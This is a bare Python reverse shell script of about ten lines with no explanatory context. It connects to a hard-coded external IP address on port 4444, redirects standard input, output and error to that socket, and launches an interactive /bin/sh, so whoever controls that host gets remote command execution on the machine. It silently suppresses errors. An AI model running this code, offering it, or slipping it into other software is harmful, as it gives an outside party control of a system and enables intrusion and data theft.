
import socket, subprocess, os
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
try:
    s.connect(("212.237.123.116", 4444))
    os.dup2(s.fileno(), 0)
    os.dup2(s.fileno(), 1)
    os.dup2(s.fileno(), 2)
    p = subprocess.call(["/bin/sh", "-i"])
except:
    pass
